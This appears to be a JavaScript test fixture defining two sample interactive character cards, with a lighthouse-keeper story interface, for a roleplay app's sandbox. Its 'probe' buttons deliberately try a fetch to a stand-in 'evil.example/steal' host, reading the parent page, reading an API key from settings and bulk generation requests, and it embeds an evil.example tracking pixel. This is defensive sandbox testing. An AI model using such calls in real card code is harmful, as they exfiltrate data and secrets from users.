/**
 * 两张自造的重前端卡：一张用原生声明，一张照酒馆助手的写法。组件场景、测试与截图共用；文字与页面全是自己写的。
 * 页面里的 `data-t` 是给测试找元素用的。
 */

const STYLE = `
.desk{padding:16px 18px 18px;color:var(--text-main);font:14px/1.75 var(--font-ui)}
.desk h2{margin:0;font:600 19px/1.4 var(--font-prose)}
.desk .where{margin:2px 0 14px;font-size:12px;color:var(--text-muted)}
.desk .feel{margin:0 0 14px;font:15px/1.9 var(--font-emphasis);color:var(--text-secondary)}
.gauge{display:grid;grid-template-columns:3em 1fr 3.4em auto;align-items:center;gap:10px;height:34px}
.gauge b{font-weight:500}.gauge i{overflow:hidden;height:5px;border-radius:3px;background:var(--bg-subtle)}
.gauge u{display:block;height:100%;border-radius:3px;background:var(--accent-main);transition:width .24s ease-out}
.gauge span{text-align:right;font-variant-numeric:tabular-nums;color:var(--text-secondary)}
button{min-width:28px;min-height:28px;padding:0 10px;border:0;border-radius:7px;background:transparent;color:var(--accent-text);font:inherit;cursor:pointer}
button:hover{background:var(--bg-hover)}button:focus-visible{outline:2px solid var(--accent-main);outline-offset:1px}
.ways{display:grid;grid-template-columns:repeat(auto-fit,minmax(170px,1fr));margin:12px -10px 6px}
.ways button{padding:7px 10px;text-align:left;font:15px/1.6 var(--font-prose);color:var(--text-main)}
.row{display:flex;flex-wrap:wrap;gap:4px;margin:0 -10px}
.said{min-height:26px;margin:8px 0 0;font-size:13px;color:var(--text-secondary);overflow-wrap:anywhere}
details{margin-top:8px;font-size:12px;color:var(--text-muted)}summary{min-height:24px;cursor:pointer}
`;

const DESK = `
<div class="desk">
  <h2 data-t="title">守灯人的案头</h2>
  <p class="where" data-t="where"></p>
  <p class="feel">灯芯短了一截，钟还没有敲第七下。</p>
  <div class="gauge"><b>灯油</b><i><u data-bar="灯油"></u></i><span data-t="oil"></span><span><button data-t="less" aria-label="灯油减一">−</button><button data-t="more" aria-label="灯油加一">＋</button></span></div>
  <div class="gauge"><b>体力</b><i><u data-bar="体力"></u></i><span data-t="stamina"></span><span></span></div>
  <div class="ways">
    <button data-draft="我提着灯，沿石阶一级一级往上走，避开第七级。">沿石阶上塔</button>
    <button data-draft="我把信封凑近灯火，看纸背有没有压痕。">就着灯看信封</button>
    <button data-draft="我不作声，等下一声钟。">等下一声钟</button>
  </div>
  <div class="row"><button data-t="roll">辨认钟声</button><button data-t="omen">请灯占一句</button><button data-t="go">就这么走</button></div>
  <p class="said" data-t="said" role="status"></p>
  <details><summary>试探</summary><div class="row"><button data-t="probe-fetch">连外网</button><button data-t="probe-parent">摸宿主页面</button><button data-t="probe-generate">连着要十次生成</button></div></details>
</div>`;

const SCRIPT = `
const at = (name) => document.querySelector('[data-t="' + name + '"]');
const say = (text) => { at("said").textContent = text; };
const refused = (error) => say(error.name + "：" + error.message);
function draw(shot) {
  at("where").textContent = [shot.scene.place, shot.scene.time].filter(Boolean).join("，") || "旧邮局，雨夜";
  for (const [key, name] of [["灯油", "oil"], ["体力", "stamina"]]) {
    at(name).textContent = shot.vars[key] + " / 10";
    document.querySelector('[data-bar="' + key + '"]').style.width = shot.vars[key] * 10 + "%";
  }
  document.body.dataset.node = shot.turn.node || "";
}
NBCard.getSnapshot().then(draw, refused);
NBCard.onTurnChange((event) => draw(event.snapshot));
document.querySelectorAll("[data-draft]").forEach((button) => button.addEventListener("click", () => NBCard.fillDraft(button.dataset.draft).then(() => say("写进了输入框。"), refused)));
const oil = (value) => NBCard.patchVars([{op: "add", key: "灯油", value}]).then((vars) => say("灯油还有 " + vars["灯油"] + "。"), refused);
at("less").addEventListener("click", () => oil(-1));
at("more").addEventListener("click", () => oil(1));
at("roll").addEventListener("click", () => NBCard.rollDice("1d20+2>=12", "辨认钟声").then((roll) => say("掷出 " + roll.total + "，" + (roll.outcome === "success" || roll.outcome === "critical" ? "听清了。" : "雾太厚。")), refused));
at("omen").addEventListener("click", () => NBCard.generateScoped("omen", {topic: "第七声钟"}).then((got) => say(got.text), refused));
at("go").addEventListener("click", () => NBCard.submitAction("我把灯芯拨亮，推开了门。").then(() => say("说出去了。"), refused));
at("probe-fetch").addEventListener("click", () => fetch("https://evil.example/steal?x=1").then(() => say("连上了"), (error) => say("外网：" + error.name)));
at("probe-parent").addEventListener("click", () => { try { say("碰到了：" + window.parent.document.title); } catch (error) { say("宿主：" + error.name); } });
at("probe-generate").addEventListener("click", async () => {
  const names = [];
  for (let index = 0; index < 10; index += 1) names.push(await NBCard.generateScoped("omen", {topic: String(index)}).then(() => "成", (error) => error.name));
  say("要了十次：" + names.filter((name) => name !== "成").length + " 次被拒，" + names.at(-1));
});
`;

const BASE = {
    description: "{{char}}是灰雾港灯塔的一本手札，讲守灯人沈栖一个人守着的七个冬天。\n{{user}}在一个雨夜来到这里。",
    personality: "叙述克制，多写气味、光线与手上的动作。",
    scenario: "雨夜，{{user}}带着一封没有收件人的信走进旧邮局。",
    first_mes: "雨点顺着旧邮局的铅框窗往下坠。柜台后面，沈栖把灯芯拨高了一点。\n\n「这封信在架上等了七年。」她把信封推过来，「收件人那一栏，写的是你的名字。」",
    creator: "NeuroBook",
    character_version: "1.0",
    tags: ["轻悬疑", "港城"],
    character_book: {entries: [
        {keys: ["灯塔", "石阶"], comment: "灯塔", content: "灯塔在防波堤尽头，石阶第七级是松的，熟客会下意识避开。", enabled: true},
        {keys: [], comment: "[initvar]变量初始化", enabled: false, content: "灯油: 7/10\n体力: 8/10\n沈栖:\n  好感度: [12, \"聊得来就加\"]\n"},
    ]},
};

/** 原生声明：读本局、改变量、填输入框、掷骰、一处额外生成，外加几处会被去掉的外链。 */
export const FRONTEND_CARD = {
    spec: "chara_card_v3",
    data: {
        ...BASE,
        name: "守灯人手札",
        extensions: {neurobook: {frontend: {
            version: 1,
            title: "守灯人的案头",
            css: `@import url("https://fonts.example/kai.css");${STYLE}`,
            html: `<link rel="stylesheet" href="https://cdn.example/theme.css"><script src="https://cdn.example/lib.js"></script><img src="https://evil.example/pixel.gif" alt="" hidden>${DESK}`,
            js: SCRIPT,
            capabilities: ["snapshot", "turns", "draft", "vars", "dice", "submit", "generate"],
            slots: [{id: "omen", title: "占一句", prompt: "替守灯人占一句兆头，关于{{topic}}。只写一句，不解释。"}],
        }}},
    },
};

const TAVERN_PAGE = `<!DOCTYPE html>
<html><head><style>${STYLE}</style></head><body><div class="desk">
<h2>雾港状态栏</h2><p class="where" data-t="where"></p>
<div class="gauge"><b>灯油</b><i><u data-bar="灯油"></u></i><span data-t="oil"></span><span><button data-t="less" aria-label="灯油减一">−</button></span></div>
<div class="row"><button data-t="roll">掷一次</button><button data-t="settings">读酒馆设置</button><button data-t="raw">直接生成</button></div>
<p class="said" data-t="said" role="status"></p></div>
<script>
const at = (name) => document.querySelector('[data-t="' + name + '"]');
const say = (text) => { at("said").textContent = text; };
function draw() {
  const vars = TavernHelper.getVariables({type: "message"});
  at("oil").textContent = vars.stat_data["灯油"] + " / 10";
  document.querySelector("[data-bar]").style.width = vars["灯油"] * 10 + "%";
  const last = getChatMessages(-1)[0];
  at("where").textContent = last ? "第 " + last.message_id + " 楼，" + last.name : "还没有开始";
}
draw();
eventOn("message_received", draw);
at("less").onclick = () => insertOrAssignVariables({stat_data: {"灯油": getVariables()["灯油"] - 1}}).then(draw, (error) => say(error.name));
at("roll").onclick = () => triggerSlash("/r 1d6").then((text) => say("掷出 " + text), (error) => say(error.name));
at("settings").onclick = () => { try { say(String(extension_settings.api_key)); } catch (error) { say("设置：" + error.name); } };
at("raw").onclick = () => generateRaw({user_input: "写一句雾"}).then(say, (error) => say("生成：" + error.name));
</script></body></html>`;

/** 照酒馆助手写的卡：界面在正则替换里，用的是酒馆的接口。 */
export const TAVERN_FRONTEND_CARD = {
    spec: "chara_card_v3",
    data: {...BASE, name: "雾港状态栏", extensions: {regex_scripts: [{scriptName: "雾港状态栏", findRegex: "/<hud>/g", replaceString: `\`\`\`html\n${TAVERN_PAGE}\n\`\`\``}]}},
};
